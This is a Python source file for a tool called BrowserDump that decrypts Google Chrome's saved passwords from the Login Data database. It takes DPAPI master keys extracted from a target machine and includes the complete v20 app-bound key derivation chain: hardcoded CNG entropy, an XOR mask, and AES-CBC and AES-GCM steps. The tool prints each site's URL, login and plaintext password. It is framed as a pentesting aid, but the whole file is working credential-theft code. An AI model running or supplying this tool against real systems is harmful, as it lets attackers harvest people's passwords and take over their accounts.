#!/usr/bin/env python3
r"""
BrowserDump -- Google Chrome Login Data decryption module.

Decrypts saved passwords from Chrome's Login Data SQLite database
using offline DPAPI master keys extracted during authorized pentesting.

v10/v11 (Chrome < 127) -- user DPAPI:
  python3 chrome_extract.py -b blobs/user -m user_masterkeys.mkf
  python3 chrome_extract.py -l "Local State" -d "Login Data" --dploot-key "{GUID}:hex"

v20 (Chrome 127+, app-bound) -- SYSTEM DPAPI + CNG key:
  python3 chrome_extract.py -b blobs/user -m user_mk.mkf \
    --system-mk system_mk.mkf --cng-key blobs/systemkeys/
  python3 chrome_extract.py -l "Local State" -d "Login Data" -m user_mk.mkf \
    --system-mk system_mk.mkf --cng-key blobs/systemkeys/

Dependencies: pycryptodome, dpapick3 (for v20).
"""
from __future__ import annotations

import argparse
import struct
import sys
import tempfile
from pathlib import Path

from Cryptodome.Cipher import AES

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from lib.dpapi import (
    MK_LINE_RE, HAS_DPAPICK3, DPAPI_BLOB_MAGIC,
    mk_lines_to_dict, dpapi_decrypt, extract_dpapi_blob, get_app_bound_blob,
    blob_guid_to_str, masterkey_guid_from_blob, parse_masterkeys_file,
    run_dploot_blob, get_key_from_dploot_blob, get_key_from_impacket,
    BrowserDumpError, MasterKeyError, DPAPIError, ProfileError,
)
from lib.chromium import (
    decrypt_chromium_login,
    resolve_profile_root,
    get_aes_key_dploot_mkfile,
    masterkey_guid_from_local_state_blob,
    try_aes_key_impacket_fallback,
    process_chromium_login_db,
    resolve_aes_key_from_blobs,
)

# CNG private key entropy used during app-bound key decryption
_CNG_PK_ENTROPY = b'xT5rZW5qVVbrvpuA\x00'

# XOR mask applied after AES-CBC decryption in the v20 key derivation chain
_XOR_KEY_V20 = bytes.fromhex(
    'CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390'
)


def get_v20_aes_key(
    local_state_path: str,
    system_mk_lines: list[str],
    user_mk_lines: list[str],
    cng_key_path: str,
    verbose: bool = False,
) -> bytes | None:
    """Derive the v20 AES key: SYSTEM DPAPI -> USER DPAPI -> AppBoundKey -> CNG + AES-CBC + XOR."""
    if not HAS_DPAPICK3:
        print("[!] v20: dpapick3 not installed (pip install dpapick3)", file=sys.stderr)
        return None

    system_mk = mk_lines_to_dict(system_mk_lines)
    user_mk = mk_lines_to_dict(user_mk_lines)

    app_blob = get_app_bound_blob(local_state_path)
    if not app_blob:
        if verbose:
            print("[!] v20: app_bound_encrypted_key not found", file=sys.stderr)
        return None
    if verbose:
        print("[*] v20: decrypting app_bound_encrypted_key...")

    # Step 1: SYSTEM DPAPI
    dec1 = dpapi_decrypt(app_blob, system_mk)
    if not dec1:
        print("[!] v20: SYSTEM DPAPI failed (check --system-mk)", file=sys.stderr)
        return None
    if verbose:
        print("  [1/6] SYSTEM DPAPI -> OK (%d bytes)" % len(dec1))

    # Step 2: USER DPAPI
    dec2 = dpapi_decrypt(dec1, user_mk)
    if not dec2:
        print("[!] v20: USER DPAPI failed (check -m/--masterkeys)", file=sys.stderr)
        return None
    if verbose:
        print("  [2/6] USER DPAPI -> OK (%d bytes)" % len(dec2))

    # Step 3: Parse AppBoundKey structure
    if len(dec2) < 8:
        print("[!] v20: AppBoundKey too short (%d bytes)" % len(dec2), file=sys.stderr)
        return None
    path_len = struct.unpack("<I", dec2[0:4])[0]
    off = 4 + path_len
    if off + 4 > len(dec2):
        print("[!] v20: AppBoundKey path_len=%d exceeds bounds" % path_len, file=sys.stderr)
        return None
    kd_len = struct.unpack("<I", dec2[off : off + 4])[0]
    kd = dec2[off + 4 : off + 4 + kd_len]
    if len(kd) < 1:
        print("[!] v20: key_data is empty", file=sys.stderr)
        return None
    flag = kd[0]
    if verbose:
        print("  [3/6] AppBoundKey: flag=0x%02x, key_data=%d bytes" % (flag, kd_len))

    if flag != 3:
        print(
            "[!] v20: flag=0x%02x not supported (expected 0x03, Chrome 137+)" % flag,
            file=sys.stderr,
        )
        return None
    if len(kd) < 93:
        print("[!] v20: key_data=%d bytes (expected 93)" % len(kd), file=sys.stderr)
        return None

    enc_aes_key = kd[1:33]
    gcm_nonce = kd[33:45]
    gcm_ct = kd[45:77]
    gcm_tag = kd[77:93]

    # Step 4: Find CNG Chrome key candidates
    cng_p = Path(cng_key_path)
    cng_files = (
        [cng_p] if cng_p.is_file()
        else sorted(cng_p.iterdir()) if cng_p.is_dir()
        else []
    )
    candidates: list[tuple[bytes, str]] = []
    for f in cng_files:
        if not f.is_file() or f.stat().st_size < 100:
            continue
        fdata = f.read_bytes()
        positions: list[int] = []
        s = 0
        while True:
            p = fdata.find(DPAPI_BLOB_MAGIC, s)
            if p < 0:
                break
            positions.append(p)
            s = p + 1
        if not positions:
            continue
        try:
            dec = dpapi_decrypt(fdata[positions[-1]:], system_mk, entropy=_CNG_PK_ENTROPY)
            if dec and len(dec) >= 44:
                candidates.append((dec[12:44], f.name))
        except Exception:
            continue

    if verbose:
        print("  [4/6] CNG: %d files, %d candidates" % (len(cng_files), len(candidates)))
    if not candidates:
        print("[!] v20: CNG key not found in %s" % cng_key_path, file=sys.stderr)
        return None

    # Step 5-6: AES-CBC(zero IV) + XOR + AES-GCM verify
    for chromekey, fname in candidates:
        try:
            dec_aes = AES.new(chromekey, AES.MODE_CBC, iv=b"\x00" * 16).decrypt(enc_aes_key)
            final_key = bytes(a ^ b for a, b in zip(dec_aes, _XOR_KEY_V20))
            v20_key = AES.new(final_key, AES.MODE_GCM, nonce=gcm_nonce).decrypt_and_verify(
                gcm_ct, gcm_tag
            )
            if verbose:
                print("  [5/6] AES-CBC + XOR -> OK (CNG: %s)" % fname)
                print("  [6/6] v20 master key obtained")
            return v20_key
        except Exception:
            if verbose:
                print("  [*] CNG %s -- did not match" % fname)
            continue

    print("[!] v20: none of the CNG keys matched", file=sys.stderr)
    return None


# -- extract() API --

def extract(
    blobs_dir: str | Path,
    masterkeys_path: str | Path,
    user: str | None = None,
    system_mk_path: str | Path | None = None,
    cng_key_path: str | Path | None = None,
    verbose: bool = False,
    host: str = "",
) -> list[dict]:
    """Programmatic entry point: decrypt Chrome passwords and return structured results.

    Args:
        blobs_dir: Path to blobs root (containing user dirs) or user profile dir.
        masterkeys_path: Path to USER master keys file ({GUID}:hex format).
        user: Optional user subdirectory name within blobs_dir.
        system_mk_path: Optional SYSTEM master keys file (for v20).
        cng_key_path: Optional CNG SystemKeys file or directory (for v20).
        verbose: Print progress to stderr.
        host: Target host identifier (for metadata).

    Returns:
        List of dicts with keys: url, username, password, browser, version, host, user.
    """
    blobs_dir = Path(blobs_dir).resolve()
    masterkeys_path = Path(masterkeys_path).resolve()

    root = resolve_profile_root(blobs_dir, user)
    aeskey, login_data_path = resolve_aes_key_from_blobs(root, masterkeys_path, verbose)

    resolved_user = user or root.name

    # v20 key
    v20_key = None
    if system_mk_path and cng_key_path:
        system_mk_lines = parse_masterkeys_file(Path(system_mk_path).resolve())
        user_mk_lines = parse_masterkeys_file(masterkeys_path)
        local_state_for_v20 = str(root / "chrome" / "Local State")
        v20_key = get_v20_aes_key(
            local_state_for_v20, system_mk_lines, user_mk_lines,
            str(cng_key_path), verbose,
        )

    logins, _ = process_chromium_login_db(str(login_data_path), aeskey, verbose, v20_key=v20_key)

    results: list[dict] = []
    for url, username, password, version in logins:
        results.append({
            "url": url,
            "username": username,
            "password": password,
            "browser": "chrome",
            "version": version,
            "host": host,
            "user": resolved_user,
        })
    return results


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Decrypt Google Chrome saved passwords (Login Data)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument(
        "-b",
        "--blobs",
        metavar="DIR",
        help="User blobs directory (containing chrome/) or blobs root with --user",
    )
    parser.add_argument("--user", metavar="NAME", help="User subdirectory if -b points to the blobs root")
    parser.add_argument(
        "-m",
        "--masterkeys",
        metavar="FILE",
        help="Master keys file (-b mode): dploot masterkeys -outputfile",
    )
    parser.add_argument("-l", "--local-state", help="Path to Local State (standalone mode without -b)")
    parser.add_argument("-d", "--login-data", help="Path to Login Data (defaults to sibling of -l)")
    parser.add_argument("-k", "--masterkey", help="DPAPI master key hex for impacket-dpapi (with -l)")
    parser.add_argument("--key", dest="key_hex", help="Pre-decrypted AES key (64 hex chars), with -l")
    parser.add_argument("--dploot-key", help="Single {GUID}:hex line for dploot blob, with -l")
    parser.add_argument(
        "--system-mk",
        metavar="FILE",
        help="SYSTEM master keys file (for v20): dploot machinemasterkeys -outputfile",
    )
    parser.add_argument(
        "--cng-key",
        metavar="PATH",
        help="CNG SystemKeys: file or directory (for v20), downloaded via collect.py -> systemkeys/",
    )
    parser.add_argument("-v", "--verbose", action="store_true")
    args = parser.parse_args()

    if args.masterkeys and not args.blobs and not args.local_state:
        parser.error("-m/--masterkeys requires -b/--blobs or -l/--local-state")

    system_mk_lines = None
    if args.system_mk:
        smk = Path(args.system_mk).resolve()
        if not smk.exists():
            parser.error("SYSTEM master keys file not found: %s" % smk)
        system_mk_lines = parse_masterkeys_file(smk)
        if args.verbose:
            print("[*] SYSTEM master keys loaded: %d" % len(system_mk_lines))

    blobs_root = None
    local_state_for_v20 = None

    if args.blobs:
        if not args.masterkeys:
            parser.error("-b/--blobs requires -m/--masterkeys")
        blobs_root = resolve_profile_root(Path(args.blobs).resolve(), args.user)
        aeskey, login_data_path = resolve_aes_key_from_blobs(
            blobs_root, Path(args.masterkeys).resolve(), args.verbose
        )
        local_state_for_v20 = str(blobs_root / "chrome" / "Local State")
        user_mk_lines = parse_masterkeys_file(Path(args.masterkeys).resolve())
    else:
        if not args.local_state:
            parser.error("Specify -b/--blobs with -m, or -l/--local-state with a key (--key, --dploot-key, -k)")
        login_data_path = args.login_data
        if not login_data_path:
            login_data_path = str(Path(args.local_state).parent / "Login Data")
        if not login_data_path or not Path(login_data_path).exists():
            parser.error("Login Data not found. Use -d or place Login Data next to -l.")
        local_state_for_v20 = args.local_state
        user_mk_lines = None
        if args.masterkeys:
            user_mk_lines = parse_masterkeys_file(Path(args.masterkeys).resolve())

        aeskey = None
        if args.key_hex:
            raw = args.key_hex.strip().replace(" ", "")
            if len(raw) < 64:
                parser.error("--key must be at least 64 hex characters (32 bytes)")
            aeskey = bytes.fromhex(raw[:64])
            if args.verbose:
                print("[*] Key from --key")
        elif args.dploot_key and args.local_state:
            if args.verbose:
                print("[*] Key from Local State + --dploot-key (dploot blob)...")
            blob = extract_dpapi_blob(args.local_state)
            with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as tf:
                tf.write(blob)
                tmp_blob = tf.name
            try:
                aeskey = get_key_from_dploot_blob(tmp_blob, mk_key_line=args.dploot_key)
            finally:
                Path(tmp_blob).unlink(missing_ok=True)
            if args.verbose:
                print("[OK] Key from dploot")
            if args.dploot_key:
                user_mk_lines = [args.dploot_key.strip()]
        elif args.masterkey and args.local_state:
            if args.verbose:
                print("[*] Key from Local State + impacket-dpapi...")
            aeskey = get_key_from_impacket(args.local_state, args.masterkey)
            if args.verbose:
                print("[OK] Key from impacket-dpapi")
        elif args.masterkeys and args.local_state:
            mk_lines_v10 = parse_masterkeys_file(Path(args.masterkeys).resolve())
            blob_v10 = extract_dpapi_blob(args.local_state)
            mk_dict_v10 = mk_lines_to_dict(mk_lines_v10) if HAS_DPAPICK3 else {}
            dec_v10 = dpapi_decrypt(blob_v10, mk_dict_v10) if mk_dict_v10 else None
            if dec_v10 and len(dec_v10) >= 32:
                aeskey = dec_v10[:32]
                if args.verbose:
                    print("[OK] v10 key from Local State + -m (dpapick3)")
            elif args.system_mk and args.cng_key:
                aeskey = b'\x00' * 32
                if args.verbose:
                    print("[*] v10 key not extracted, proceeding with v20 decryption")
            else:
                raise DPAPIError(
                    "v10 key could not be decrypted from Local State. "
                    "Check master keys (-m) or use --dploot-key."
                )
        elif args.system_mk and args.cng_key:
            aeskey = b'\x00' * 32
            if args.verbose:
                print("[*] v20-only mode (no v10 key provided)")
        else:
            parser.error("Need --key, --dploot-key with -l, -k with -l, or -m with -l")

    v20_key = None
    if system_mk_lines and local_state_for_v20 and args.cng_key:
        if not user_mk_lines:
            user_mk_lines = []
        v20_key = get_v20_aes_key(
            local_state_for_v20, system_mk_lines, user_mk_lines,
            args.cng_key, args.verbose,
        )
        if v20_key:
            if args.verbose:
                print("[OK] v20 AES key obtained (%d bytes)" % len(v20_key))
        else:
            print("[!] v20: key not obtained", file=sys.stderr)
    elif system_mk_lines and local_state_for_v20 and not args.cng_key:
        print("[!] v20: --cng-key not specified (required for v20)", file=sys.stderr)

    logins, v20_count = process_chromium_login_db(str(login_data_path), aeskey, args.verbose, v20_key=v20_key)
    print("")
    if blobs_root:
        print("[*] Decrypted logins (Google Chrome)")
        print("    Blobs: %s" % blobs_root)
    else:
        print("[*] Decrypted logins")
    print("    Total: %d" % len(logins))

    decrypted_ok = sum(1 for (_, _, p, _) in logins if p)
    v20_decrypted = sum(1 for (_, _, p, v) in logins if v == "v20" and p)
    if v20_count > 0:
        if v20_key:
            print("    v20 (app-bound): %d (decrypted: %d)" % (v20_count, v20_decrypted))
        else:
            print("    v20 (app-bound, need --system-mk + --cng-key): %d" % v20_count)
    if decrypted_ok:
        print("    Passwords decrypted: %d" % decrypted_ok)
    elif logins and not args.verbose:
        print("    (no passwords decrypted -- run with -v for details)")

    print("")
    hdr = "  %-40s %-25s %-25s %s" % ("URL", "Login", "Password", "Ver")
    print(hdr)
    print("  " + "-" * (len(hdr) - 2))
    for url, username, pwd, ver in logins:
        u = url if len(url) <= 40 else url[:37] + "..."
        print("  %-40s %-25s %-25s %s" % (u, username, pwd or "", ver))


if __name__ == "__main__":
    main()
